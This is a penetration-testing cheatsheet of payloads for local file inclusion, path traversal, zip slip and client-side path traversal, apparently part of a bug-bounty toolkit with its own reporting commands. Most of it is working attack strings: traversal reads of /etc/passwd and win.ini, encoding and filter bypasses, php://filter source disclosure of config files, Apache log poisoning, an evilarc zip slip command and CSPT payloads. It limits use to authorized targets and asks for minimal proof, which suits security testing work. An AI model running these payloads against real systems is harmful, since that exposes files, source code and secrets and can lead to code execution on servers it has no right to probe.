<!-- Original hiroX cheatsheet. Sources: PayloadsAllTheThings (MIT), Claude-BugHunter (CC BY 4.0). Payload strings preserved; prose original. -->
# LFI and path traversal payload cheatsheet

Covers local file inclusion, path traversal, zip slip, and client-side path traversal (CSPT).

## When to use

Use this when a parameter names a file, template, language, theme, or archive entry, or when client-side code builds a path from user input. Signals are `page=`, `file=`, `path=`, `download=`, or `template=` parameters, file-serving endpoints, archive upload and extraction features, and frontend calls such as `fetch('/api/' + id)`. LFI includes or executes a file; path traversal only reads one, but the confirmation standard is the same.

## Contexts and signals

| Topic | Context | What to try | What proves it |
|---|---|---|---|
| LFI | `page=`, `lang=`, `template=` | `../../../../etc/passwd` | real file contents, not your path |
| LFI | PHP include sink | `php://filter/convert.base64-encode/resource=index.php` | base64 decodes to valid source |
| Traversal | Download or serve endpoint | encoded `../` variants | file body returned |
| Traversal | Windows target | `..\..\windows\win.ini` | `[fonts]` or other file body |
| Zip slip | Archive upload and extract | entry named `../../bf73918.txt` | canary written outside the extraction directory |
| CSPT | Frontend fetch path | `../admin` in an id parameter | request lands on a different endpoint |

## Canary

For reads, compare a real path with a missing twin: `/etc/passwd` must return `root:x:0:0:` while `/etc/passwd-bf73918` returns nothing or an error. For writes and zip slip, use a unique filename such as `bf73918.txt` outside the extraction directory and never touch system files. For blind reads, use a per-sink OOB host (`lfi-page.<collab>`) and a unique token.

## Minimal payloads

### LFI and path traversal

| Goal | Payload |
|---|---|
| Basic Linux read | `../../../../etc/passwd` |
| Basic Windows read | `..\..\..\windows\win.ini` |
| Once-stripped filter | `....//....//....//etc/passwd` |
| Encoded dots | `%2e%2e%2f%2e%2e%2fetc%2fpasswd` |
| Double encoding | `%252e%252e%252fetc%252fpasswd` |
| Appended extension | `../../../etc/passwd%00` on legacy PHP, or trailing `?` or `#` |
| Source disclosure | `php://filter/convert.base64-encode/resource=../app/config.php` |
| Filter chain | generated `php://filter/convert.iconv...` string from a public chain generator |
| Log poison | include `/var/log/apache2/access.log` after setting a PHP User-Agent |

### Zip slip

```bash
python evilarc.py bf73918.txt -o unix -f bf73918.zip -p var/www/html/ -d 8
# or include a tar entry that is a symlink to a benign readable file
```

### Client-side path traversal

```text
?newsitemid=../pricing/default.js?cb=alert(73918)//
?inviteCode=123/../../../cards/<id>/cancel?a=
```

## Encoding and bypasses

- Slash styles: `../`, `..\`, `..\/`, and mixed `....\/`.
- URL encoding: `%2e%2e%2f`, double `%252e%252e%252f`, dots only `%2e%2e%2f`, overlong `%c0%ae%c0%ae%c0%af` on legacy servers.
- Unicode: `%u002e%u002e%u2215` on old IIS and Java stacks.
- Semicolon: `..;/` for front-end to Tomcat path confusion.
- Fixed prefix: add enough `../` to escape, or use an absolute path when no prefix is forced.
- Literal blocklist: `/etc/./passwd`, `/etc//passwd`.
- Suffix append: trailing `?` or `#` truncation; null byte `%00` only below PHP 5.3.4.
- Archive: entry names with `../`, absolute names, or symlinks, since tar preserves them.
- CSPT: encode `../` as `%2e%2e%2f` when the frontend decodes, and end the injected path with `?` or `#`.

## Confirmation

For reads, the response must contain known file content: `/etc/passwd` with `root:x:0:0:` or base64 that decodes to valid source. For blind reads, require an OOB callback or a stable triple diff across a known file, a missing file, and a second known file. For zip slip, prove the unique canary exists outside the extraction directory or that a benign canary file was overwritten; never modify system files. For CSPT, show the request landing on the unintended endpoint with the victim's session and the response or state change that follows. Control: the missing-file twin and a benign parameter value.

## False positives and traps

- Your path is echoed in an error; the formatter printed it and the file was not read.
- A status change on `../` comes from a WAF or canned block page, not the filesystem.
- The response differs from reflection, caching, or a generic 404; diff against a clean baseline.
- Base64 output decodes to garbage; that is not a source read.
- Zip slip names are sanitized by the extractor; prove the outside write with a canary.
- CSPT needs a real state change or cross-origin impact; a fetch to another path alone can be harmless.

## Write-back

```bash
hx coverage set --class <class> --shape '<shape>' --identity <identity> \
  --verdict tested|blocked|not_applicable|partial --evidence '<path>' --note '<what died>'
```

Use `--class lfi` for this sheet. New endpoint: `hx op add --method GET --url '<URL>' --auth <identity>`. Confirmed Medium or above: `hx finding add --title ... --severity ... --class lfi --asset ...` then `hx report new --finding <F-ID>`.

Authorized, in-scope targets only. Keep the proof minimal, do not bulk-extract data, and redact cookies, tokens, and third-party PII from evidence.
